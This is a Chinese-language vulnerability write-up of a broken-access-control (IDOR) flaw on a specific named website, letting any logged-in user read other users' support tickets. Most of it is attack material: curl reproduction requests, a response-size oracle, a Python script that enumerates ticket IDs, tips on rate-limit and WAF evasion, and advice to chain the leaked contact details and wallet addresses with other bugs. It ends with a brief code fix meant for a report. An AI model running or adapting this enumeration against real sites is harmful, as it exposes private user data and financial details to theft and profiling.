# GCRIG /account/user/support-ticket/show/{uuid} —— 登录后 IDOR 读他人工单

## 1. 漏洞位置与成因

- 入口：`GET /account/user/support-ticket/show/{uuid}`
- 鉴权：仅 `auth` 中间件（必须登录），**控制器内没有 `where('user_id', auth()->id())` 之类的归属过滤**
- 结果：任意普通用户可凭 uuid 读取任意工单的标题与完整对话线程（水平越权 / broken access control）

前端列表 `/account/user/support-ticket` 只展示自己的工单，所以漏洞不体现在 UI 上，必须直连接口。

## 2. uuid 形态与 oracle

- uuid 格式：`SUPT` + 6 位数字，例如 `SUPT778982`
- 存在性判定（本环境实测稳定）：

| 响应 | 含义 |
|---|---|
| `HTTP 200`，`Content-Length` ≈ 56,000–59,000，`<title>GCRIG - Reply Ticket</title>` | 工单存在且可读 |
| `HTTP 500`，`Content-Length` = 5199，正文 `Server Error` | 工单不存在（模型 findOrFail 抛异常，全局 handler 兜底） |

两者长度差 ~800 字节以上，用 `%{size_download}` 一列即可分流，比读正文快得多。

## 3. 复现步骤

### 3.1 准备会话

需要一个已注册且邮箱验证的普通用户（不需要任何特权）：

```
Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>
```

### 3.2 造一条自己的工单（拿合法正样本）

```bash
COOKIE='gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>'

curl -s -b "$COOKIE" -c "$COOKIE" \
  https://gcrig.com/account/user/support-ticket/new -o new.html
TOKEN=$(grep -oP 'name="_token" value="\K[^"]+' new.html | head -1)

curl -s -b "$COOKIE" -c "$COOKIE" -D headers.txt -o body.html \
  -X POST https://gcrig.com/account/user/support-ticket/new-store \
  -H "Origin: https://gcrig.com" \
  -H "Referer: https://gcrig.com/account/user/support-ticket/new" \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode "title=ZZ9-ENUM-x" \
  --data-urlencode "message=ZZ9-MARKER-OWN-x"
```

从 `Location` 或工单列表页取到自己的 uuid（形如 `SUPT450765`），记作 `OWN_UUID`。

### 3.3 三条对照请求

```bash
# A. 正样本：自己的工单
curl -s -b "$COOKIE" -o pos.html -w '%{http_code} %{size_download}\n' \
  "https://gcrig.com/account/user/support-ticket/show/$OWN_UUID"
# → 200 59264，<title>GCRIG - Reply Ticket</title>，正文含 ZZ9-ENUM-x / ZZ9-MARKER-OWN-x

# B. 负样本：不存在的 uuid
curl -s -b "$COOKIE" -o nul.html -w '%{http_code} %{size_download}\n' \
  "https://gcrig.com/account/user/support-ticket/show/SUPT000000"
# → 500 5199，正文 'Server Error'

# C. 跨用户：他人的工单（该 uuid 不出现在本账号列表里）
curl -s -b "$COOKIE" -o other.html -w '%{http_code} %{size_download}\n' \
  "https://gcrig.com/account/user/support-ticket/show/SUPT778982"
# → 200 57835，<title>GCRIG - Reply Ticket</title>，正文为他人工单线程
```

C 与 A 同构、与 B 明显区分，即判定成立。

### 3.4 批量探测脚本

```python
import random, requests

S = requests.Session()
S.headers.update({
    "Cookie": "gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
})

hits = []
for _ in range(50):
    u = "SUPT%06d" % random.randint(0, 999999)
    r = S.get(f"https://gcrig.com/account/user/support-ticket/show/{u}", timeout=15)
    if r.status_code == 200 and len(r.content) > 20000:
        hits.append((u, len(r.content)))
        print("HIT", u, len(r.content))
    else:
        print(u, r.status_code, len(r.content))
print("hits:", hits)
```

注意并发不要太高（实测 6–8 线程可稳定），遇 429/403 退避；该接口是只读的，但仍应控制速率避免触发风控。

## 4. 实测数据（本环境）

- 正样本 `SUPT450765`：200 / 59264B，含自建 title + marker
- 跨用户 `SUPT778982`：200 / 57835B，属另一账号，本账号列表中无此 uuid
- 负样本 `SUPT000000` / `SUPT123456` / `ZZ9NOPE`：均 500 / 5199B `Server Error`
- 随机抽样 3225 次（区间外全部 500/5199B）：**0 命中**
  → 结论：存量工单稀疏，随机枚举 ROI 低；应从邮件通知、页面跳转、分享链接等处获取 uuid 后定向验证

## 5. 影响与定级

- 读：他人支持工单全文（用户联系方式、充值/提现问题描述、订单号、钱包地址等）
- 不涉及写入，但泄露内容常含资金与身份线索，可与其他漏洞（如提现 IDOR、APP_KEY 复用）串联做账号画像
- 定级 high（水平越权读敏感业务数据，受众为全部注册用户）

## 6. 修复建议（供报告使用）

```php
// Before
$ticket = SupportTicket::findOrFail($uuid);

// After
$ticket = SupportTicket::where('user_id', auth()->id())
                       ->where('uuid', $uuid)
                       ->firstOrFail();
```

同时把 uuid 从自增可预测格式换成 UUIDv4 / 随机 128bit，降低枚举面（纵深防御，不是根本修复）。

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| 302 → /account/login | 会话失效或邮箱未验证 |
| 全部 500 / 5199 | uuid 真的不存在；先用自建工单确认路由可达 |
| 403 / 挑战页 | 前置 openresty 或 reCAPTCHA 挑战未解，需带完整浏览器 UA 的会话 |
| 200 但长度异常小 | 命中空工单或模板改版，重新用自建工单校准长度区间 |
